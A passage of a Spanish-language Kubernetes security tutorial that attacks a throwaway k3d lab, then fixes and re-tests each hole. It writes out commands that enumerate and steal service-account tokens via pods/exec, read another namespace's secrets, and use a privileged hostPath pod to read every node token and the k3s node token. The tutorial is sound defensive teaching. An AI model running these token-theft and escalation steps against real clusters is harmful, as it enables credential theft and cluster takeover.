**Paso 3: Agregar la cuenta que el atacante realmente va a querer**

<br />

Una pieza más. En el mismo namespace `shop` deployamos un pod "deployer" de CI. Su service account
está vinculado a un ClusterRole que puede leer secrets en todo el cluster. Este es el otro error
clásico: alguien estaba debugueando un pipeline roto, el deployer seguía fallando con errores de
permisos, y para que funcionara le dieron lectura amplia de secrets "solo por ahora." Nunca se volvió
atrás.

<br />

```yaml
# 02-deployer.yaml
apiVersion: v1
kind: ServiceAccount
metadata:
  name: deployer
  namespace: shop
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: deployer
rules:
  - apiGroups: [""]
    resources: ["secrets"]
    verbs: ["get", "list"]     # a nivel cluster. cada secret, cada namespace.
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: deployer
subjects:
  - kind: ServiceAccount
    name: deployer
    namespace: shop
roleRef:
  kind: ClusterRole
  name: deployer
  apiGroup: rbac.authorization.k8s.io
---
apiVersion: apps/v1
kind: Deployment
metadata:
  name: deployer
  namespace: shop
spec:
  replicas: 1
  selector:
    matchLabels: {app: deployer}
  template:
    metadata:
      labels: {app: deployer}
    spec:
      serviceAccountName: deployer
      containers:
        - name: deployer
          image: curlimages/curl:8.11.1
          command: ["sleep", "infinity"]
```

<br />

```bash
kubectl apply -f 02-deployer.yaml
kubectl -n shop rollout status deploy/deployer --timeout=90s
```

<br />

El lab está listo. Tenemos un pod web comprometido, un pod deployer con permisos excesivos sentado al
lado, y los secrets que queremos a dos namespaces de distancia. Hora de atacar.

<br />

##### **Ataque 1: el token que todo pod lleva**
Metámonos en el pod web, como lo haría un atacante después de reventar la app. De acá en adelante, el
prompt de la shell está dentro del contenedor.

<br />

```bash
POD=$(kubectl -n shop get pod -l app=web -o jsonpath='{.items[0].metadata.name}')
kubectl -n shop exec -it $POD -- sh
```

<br />

Lo primero que chequea cualquier atacante es si se montó un token de service account. Por defecto, se
montó:

<br />

```bash
ls -l /var/run/secrets/kubernetes.io/serviceaccount/
```

<br />

```plaintext
lrwxrwxrwx 1 root root 13 ca.crt    -> ..data/ca.crt
lrwxrwxrwx 1 root root 16 namespace -> ..data/namespace
lrwxrwxrwx 1 root root 12 token     -> ..data/token
```

<br />

Ahí está: un bearer token, el certificado CA del API server, y el namespace, todo entregado al
contenedor gratis. Ese token autentica como `system:serviceaccount:shop:web`. El atacante no necesita
tu kubeconfig. Ya tiene una credencial.

<br />

La jugada más inteligente no es empezar a tocar endpoints al azar. Es preguntarle amablemente al API
server qué tiene permitido hacer este token. Kubernetes tiene un endpoint justo para eso,
`SelfSubjectRulesReview`, que es lo que `kubectl auth can-i --list` llama por debajo. Desde adentro del
pod, con nada más que `curl`:

<br />

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
API=https://kubernetes.default.svc

curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -X POST $API/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -d "{\"kind\":\"SelfSubjectRulesReview\",\"apiVersion\":\"authorization.k8s.io/v1\",\"spec\":{\"namespace\":\"$NS\"}}" \
  | jq -r '.status.resourceRules[] | "\(.verbs) \(.resources)"'
```

<br />

```plaintext
["create"] ["selfsubjectaccessreviews","selfsubjectrulesreviews"]
["create"] ["selfsubjectreviews"]
["get","list","watch"] ["pods","configmaps","secrets"]
["create"] ["pods/exec"]
```

<br />

En una sola llamada, el atacante ahora tiene un mapa de todo lo que el token `web` puede hacer en su
namespace: leer pods, configmaps y secrets, y crear `pods/exec`. Las primeras dos líneas son los
endpoints de auto-revisión que todo token puede llamar. Las últimas dos son los errores de nuestro
manifiesto, y el atacante los lee tan claro como nosotros.

<br />

Este es el hábito más importante de entender como defensor: **el token en el pod es una herramienta de
enumeración para el atacante.** Lo que sea que le otorgues a un workload, se lo estás otorgando a quien
sea que comprometa ese workload, y lo puede listar en un solo request. El mínimo privilegio no es un
lujo; es el tamaño de tu radio de explosión, escrito.

<br />

##### **Ataque 2: errores de RBAC que se vuelven movimiento lateral**
El token `web` puede leer secrets, pero solo en su propio namespace. Los secrets que realmente
queremos viven en `payments`. Confirmemos que el límite del namespace aguanta probando la lectura
directa desde el pod web:

<br />

```bash
curl -s -o /dev/null -w "%{http_code}\n" \
  --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $API/api/v1/namespaces/payments/secrets
```

<br />

```plaintext
403
```

<br />

Bien. Un Role con namespace solo otorga dentro de su namespace, y eso funciona exactamente como fue
diseñado. Mucha gente se detiene acá y concluye que el cluster está bien. No lo está, por culpa de ese
segundo error: `pods/exec`.

<br />

El token `web` puede crear una sesión de exec en cualquier pod de `shop`, y justo al lado está el pod
`deployer`, cuyo token puede leer secrets en todo el cluster. El atacante no necesita romper el límite
del namespace. Simplemente toma prestada una identidad más poderosa que está a un `exec` de distancia.

<br />

```bash
# todavía dentro del pod web, pero esto es exactamente lo que autoriza pods/exec:
# saltar al pod deployer y leer su token montado
DEP=deployer-xxxxxxxxxx-yyyyy   # de: kubectl -n shop get pods
kubectl -n shop exec $DEP -- cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

<br />

Ese único comando es todo el movimiento lateral. `pods/exec` no es una comodidad de solo lectura; es
la capacidad de correr comandos arbitrarios como cualquier pod del namespace, lo que significa heredar
la identidad de ese pod. Ahora el atacante tiene el token del deployer, y el deployer puede leer
secrets en cualquier lado:

<br />

```bash
STOLEN=<el token del deployer del comando anterior>

curl -s --cacert $CACERT -H "Authorization: Bearer $STOLEN" \
  $API/api/v1/namespaces/payments/secrets/stripe-key \
  | jq -r '.data.key' | base64 -d
```

<br />

```plaintext
PLACEHOLDER_stripe_live_key
```

<br />

El secret de `payments` que le devolvió `403` al token `web` sale directo cuando se pide con el token
`deployer`. El límite del namespace nunca se rompió. Lo rodeamos, a través de un pod que tenía
demasiado poder y una cuenta que tenía permitido meterse en él.

<br />

Un detalle que vale la pena internalizar mientras tenemos el token robado en la mano. La gente asume
que estos tokens son de corta duración, así que el robo es una ventana breve. Chequeemos la expiración
real decodificando el payload del JWT:

<br />

```bash
echo "$STOLEN" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq '{exp, iat}'
```

<br />

```plaintext
{
  "exp": 1828151361,
  "iat": 1796615361
}
```

<br />

Eso es `exp - iat = 31536000` segundos. Un año. Por defecto el API server corre con
`--service-account-extend-token-expiration` activado, que estira la vida de los tokens bound a un año
por compatibilidad hacia atrás. El token todavía está bound al pod y se invalida si el pod se borra,
pero mientras ese pod corra, un token robado sirve por muchísimo tiempo. El robo no es una ventana
breve para nada.

<br />

> Errores comunes de los que depende este ataque, todos aparecieron en un solo manifiesto chico:
>
> * **`pods/exec` tratado como solo lectura.** Es ejecución remota de código como otra identidad. Otorgalo casi nunca, y nunca junto con un binding amplio.
> * **Una cuenta de CI con lectura de secrets a nivel cluster.** El deployer solo deploya a `shop`, pero su ClusterRole lee cada secret del cluster.
> * **Dos cuentas débiles en el mismo namespace.** Ninguna es peligrosa sola. Ponelas lado a lado y una se vuelve una escalera hacia la otra.

<br />

##### **Ataque 3: los pods privilegiados se adueñan del nodo**
Los primeros dos ataques se quedaron dentro de la API. Este la deja. Si un atacante puede crear pods
(un punto de apoyo con `create` sobre pods, o una cuenta de CI comprometida que deploya), y nada frena
un pod privilegiado, entonces el aislamiento del cluster es una sugerencia.

<br />

Acá hay un pod que pide todo: `privileged: true`, el namespace de PID del host, y un mount `hostPath`
de todo el filesystem raíz del nodo en `/host`.

<br />

```yaml
# 03-privesc-pod.yaml
apiVersion: v1
kind: Pod
metadata:
  name: debug-tools
  namespace: shop
spec:
  hostPID: true
  containers:
    - name: tools
      image: alpine:3.21
      command: ["sleep", "infinity"]
      securityContext:
        privileged: true
      volumeMounts:
        - name: host
          mountPath: /host
  volumes:
    - name: host
      hostPath:
        path: /
```

<br />

En un cluster sin control de admisión, esto se acepta sin quejas:

<br />

```bash
kubectl apply -f 03-privesc-pod.yaml
kubectl -n shop wait --for=condition=Ready pod/debug-tools --timeout=60s
```

<br />

```plaintext
pod/debug-tools created
pod/debug-tools condition met
```

<br />

Ese mount `hostPath: /` significa que el contenedor puede leer y escribir todo el filesystem del nodo.
Y el filesystem del nodo contiene el directorio del kubelet, que contiene el token de service account
montado de **cada pod en ese nodo**:

<br />

```bash
kubectl -n shop exec debug-tools -- sh -c \
  'ls /host/var/lib/kubelet/pods/*/volumes/kubernetes.io~projected/*/token | head -5; \
   echo ---; \
   ls /host/var/lib/kubelet/pods/*/volumes/kubernetes.io~projected/*/token | wc -l'
```

<br />

```plaintext
/host/var/lib/kubelet/pods/346f7ed9-.../kube-api-access-lx756/token
/host/var/lib/kubelet/pods/35fcf3ad-.../kube-api-access-vjs4h/token
/host/var/lib/kubelet/pods/a1abb160-.../kube-api-access-gxvj8/token
/host/var/lib/kubelet/pods/a7dffa71-.../kube-api-access-lxjn4/token
/host/var/lib/kubelet/pods/e2b1936f-.../kube-api-access-z9smf/token
---
6
```

<br />

Cada token de cada pod del nodo, legible desde un contenedor. El token del deployer por el que tanto
trabajamos con `exec` en el Ataque 2 está sentado nomás en esta lista. Y en un cluster k3s de un solo
nodo, los propios secrets del control plane están en el mismo disco:

<br />

```bash
kubectl -n shop exec debug-tools -- cat /host/var/lib/rancher/k3s/server/node-token
```

<br />

```plaintext
K102afc1aba2f3...
```

<br />

Ese es el node token de k3s. Con él, un atacante puede unir un nodo al cluster, y desde el mismo
filesystem del host puede alcanzar las claves del CA del cluster y acuñar credenciales para
cualquiera. En este punto ya no es un pod comprometido; es un cluster comprometido. Un pod privilegiado
con un host mount no es "un contenedor con permisos extra." Es root en el nodo con pasos extra.

<br />

##### **Arreglándolo, y probando el arreglo**
Ahora la otra mitad. Vamos a aplicar un arreglo por ataque e inmediatamente volver a correr el ataque
que nos venció. Un arreglo que no probaste contra el ataque real es una esperanza, no un control.

<br />

**Primero el Arreglo 3: frenar pods privilegiados con Pod Security Admission**

<br />

Empezamos acá porque es el cambio de mayor impacto y no necesita código. Pod Security Admission viene
integrado en Kubernetes. Etiquetar un namespace con `enforce: restricted` hace que el API server
rechace cualquier pod que no cumpla el perfil restricted, que prohíbe contenedores privilegiados,
namespaces del host y mounts `hostPath`, exactamente las cosas que necesitó el Ataque 3.

<br />

```bash
kubectl label namespace shop \
  pod-security.kubernetes.io/enforce=restricted \
  pod-security.kubernetes.io/enforce-version=latest --overwrite
```

<br />

```plaintext
Warning: existing pods in namespace "shop" violate the new PodSecurity enforce level "restricted:latest"
Warning: debug-tools: host namespaces, privileged, allowPrivilegeEscalation != false, ...
namespace/shop labeled
```

<br />

Fijate en el warning: etiquetar no mata los pods que ya están corriendo (el pod del Ataque 3 sobrevive
hasta que lo borres), pero cada pod nuevo ahora se chequea. Volvé a correr el ataque exacto del Ataque
3:

<br />

```bash
kubectl apply -f 03-privesc-pod.yaml
```

<br />

```plaintext
Error from server (Forbidden): error when creating "03-privesc-pod.yaml": pods "debug-tools"
is forbidden: violates PodSecurity "restricted:latest": host namespaces (hostPID=true),
privileged (container "tools" must not set securityContext.privileged=true),
allowPrivilegeEscalation != false (...), restricted volume types (volume "host" uses
restricted volume type "hostPath"), runAsNonRoot != true (...), seccompProfile (...)
```

<br />

El ataque que nos dio el nodo ahora nos da un rechazo que nombra cada regla que rompió. Esta sola
etiqueta cierra toda la clase de "pod privilegiado se adueña del nodo" en el namespace.

<br />

**Arreglo 2: achicar el Role a lo que el workload realmente necesita**

<br />

El Role `web` tenía lectura de `secrets` y `pods/exec`. El frontend web no necesita ninguno de los
dos. Lee un configmap. Así que el Role debería otorgar exactamente eso y nada más:

<br />

```yaml
# 04-web-role-fixed.yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: web
  namespace: shop
rules:
  - apiGroups: [""]
    resources: ["configmaps"]
    verbs: ["get", "list", "watch"]
```

<br />

```bash
kubectl apply -f 04-web-role-fixed.yaml
kubectl -n shop auth can-i create pods/exec --as=system:serviceaccount:shop:web
kubectl -n shop auth can-i list secrets   --as=system:serviceaccount:shop:web
```

<br />

```plaintext
no
no
```

<br />

El movimiento lateral del Ataque 2 dependía enteramente de `pods/exec`. Con el Role achicado, el token
web ya no puede hacer exec al pod deployer, y la cadena de escalación se corta en el primer eslabón.
Fijate que usamos `kubectl auth can-i --as=...` para verificar, la misma enumeración que corrió el
atacante, convertida en un test. Esto vale la pena construirlo en el CI: afirmar qué puede y qué no
puede hacer cada service account.

<br />

Ya que estamos, la lectura de secrets a nivel cluster del deployer también debería volverse un Role con
namespace. Si solo deploya a `shop`, un `Role` en `shop` es todo lo que necesitó, y el
ClusterRoleBinding debería borrarse. El principio es el mismo del artículo de
[operadores con permisos excesivos](/blog/the-hidden-dangers-of-overprivileged-kubernetes-operators):
preferí un `Role` con namespace antes que un `ClusterRole` cada vez que puedas.

<br />

**Arreglo 1: no montar un token que el workload no usa**

<br />

El frontend web nunca llama a la API de Kubernetes. Así que no debería tener token para nada. Apagás el
automount en el pod (o en el service account), y ya que estamos redeployando, hacemos que el pod cumpla
el perfil restricted que recién empezamos a aplicar:

<br />

```yaml
# 05-web-hardened.yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: web
  namespace: shop
spec:
  replicas: 1
  selector:
    matchLabels: {app: web}
  template:
    metadata:
      labels: {app: web}
    spec:
      serviceAccountName: web
      automountServiceAccountToken: false   # sin token en el pod
      containers:
        - name: web
          image: curlimages/curl:8.11.1
          command: ["sleep", "infinity"]
          securityContext:
            runAsNonRoot: true
            runAsUser: 1000
            allowPrivilegeEscalation: false
            readOnlyRootFilesystem: true
            capabilities: {drop: ["ALL"]}
            seccompProfile: {type: RuntimeDefault}
```

<br />

```bash
kubectl apply -f 05-web-hardened.yaml
kubectl -n shop rollout status deploy/web --timeout=90s
POD=$(kubectl -n shop get pod -l app=web -o jsonpath='{.items[0].metadata.name}')
kubectl -n shop exec $POD -- ls /var/run/secrets/kubernetes.io/serviceaccount/
```

<br />

```plaintext
ls: /var/run/secrets/kubernetes.io/serviceaccount/: No such file or directory
command terminated with exit code 1
```

<br />

El Ataque 1 arrancó listando ese directorio. Ahora no hay nada que listar. Un pod web comprometido no
tiene credencial de Kubernetes para enumerar, ni token para presentar, y porque el pod además cumple el
perfil restricted, tampoco puede volverse el pod privilegiado del Ataque 3. El punto de apoyo sigue
siendo un punto de apoyo, pero es un callejón sin salida.

<br />

##### **La checklist del defensor**
Todo lo de arriba se colapsa en una lista corta que podés aplicar a cualquier namespace hoy. Está
ordenada por impacto sobre esfuerzo, así que empezá desde arriba.

<br />

> * **1. Aplicá Pod Security Admission `restricted`** a nivel de namespace. Una etiqueta cierra pods privilegiados, namespaces del host y host mounts. Empezá en modo `warn` para ver qué se rompe, después cambiá a `enforce`.
> * **2. Apagá el automount de tokens** para cada workload que no llama a la API de Kubernetes. Poné `automountServiceAccountToken: false` en el pod o en el service account.
> * **3. Nunca otorgues `pods/exec`, `pods/attach` ni `pods/ephemeralcontainers`** a un workload. Son ejecución remota de código como cualquier pod del namespace.
> * **4. Preferí `Role` antes que `ClusterRole`.** La lectura de secrets a nivel cluster casi nunca es lo que un workload necesita. Achicalo al namespace que realmente toca.
> * **5. Tratá list/get de `secrets` como un permiso privilegiado.** Auditá quién lo tiene con `kubectl auth can-i --list --as=system:serviceaccount:<ns>:<name>`.
> * **6. Afirmá permisos en el CI.** Los mismos chequeos de `auth can-i` que usamos para probar los arreglos hacen una gran suite de tests. Si un service account gana `pods/exec` o lectura de secrets del cluster, fallá el build.

<br />

Los Ataques 1 y 2 son RBAC puro: se frenan otorgando menos. El Ataque 3 es aislamiento: se frena con
control de admisión. Necesitás ambos. RBAC decide qué le puede pedir un pod a la API; Pod Security
decide qué le puede hacer un pod al nodo. Un atacante va a probar el que te olvidaste.

<br />

##### **Probalo vos mismo**
Acá está la mitad defensiva como un ejercicio rápido: enumerá qué puede hacer el service account `web`,
detectá el permiso peligroso, achicalo, y probá que ya no está. Los mismos comandos que corrimos
arriba.

<div id="ch-bdk-rbac-lockdown" phx-hook="Challenge" phx-update="ignore" data-challenge="bdk-rbac-lockdown" data-mode="scripted"></div>

<br />

##### **Limpieza**
Esta es la parte que la gente se saltea y después lamenta. El lab tiene un pod privilegiado, RBAC
demasiado amplio, y secrets adentro. Borrá todo el cluster cuando termines. k3d lo hace en un comando,
y como cada contenedor vive dentro de ese cluster, esto no deja nada atrás:

<br />

```bash
~/bdk-lab/bin/k3d cluster delete bdk-lab
```

<br />

```plaintext
INFO[0000] Deleting cluster 'bdk-lab'
INFO[0002] Deleting cluster network 'k3d-bdk-lab'
INFO[0002] Successfully deleted cluster bdk-lab!
```

<br />

Si querés dejar el lab para el próximo artículo, está bien también, solo acordate de que es un cluster
deliberadamente inseguro y nunca debería ser alcanzable desde otra cosa que no sea tu laptop.

<br />

##### **Notas finales**
En este artículo armamos un cluster descartable de k3d y lo atacamos de la forma en que alguien lo
haría después de comprometer un solo pod. Usamos el token de service account automontado para enumerar
nuestros propios permisos, convertimos un permiso de `pods/exec` en robar el token de una cuenta más
privilegiada y leer secrets en otro namespace, y usamos un pod privilegiado con host mount para leer
cada token del nodo y el propio node token de k3s. Después cerramos cada camino con Pod Security
Admission, un Role achicado, y apagando el automount de tokens, y volvimos a correr cada ataque para
probar que el arreglo aguantó.

<br />

El hilo que atraviesa los tres es el mismo: un pod comprometido hereda exactamente lo que le otorgaste
al workload, ni más ni menos. Atacar tu propio cluster es la forma más rápida de sentir el peso de cada
permiso, porque lo ves convertirse en acceso en tiempo real.

<br />

En el próximo artículo vamos a dejar estos mismos ataques corriendo y cambiar de lado por completo.
Vamos a activar el audit logging del API server, deployar Falco, y conectar los dos a Loki y Grafana,
después vamos a reproducir cada ataque de este artículo y ver cuáles podemos detectar de verdad, y
cuáles se escapan calladitos.

<br />

Espero que te haya resultado util y lo hayas disfrutado, hasta la proxima!

<br />

##### **Errata**
Si encontras algun error o tenes alguna sugerencia, por favor mandame un mensaje para que se corrija.

Tambien, podes revisar el codigo fuente y los cambios en los [fuentes aca](https://github.com/kainlite/tr)

<br />
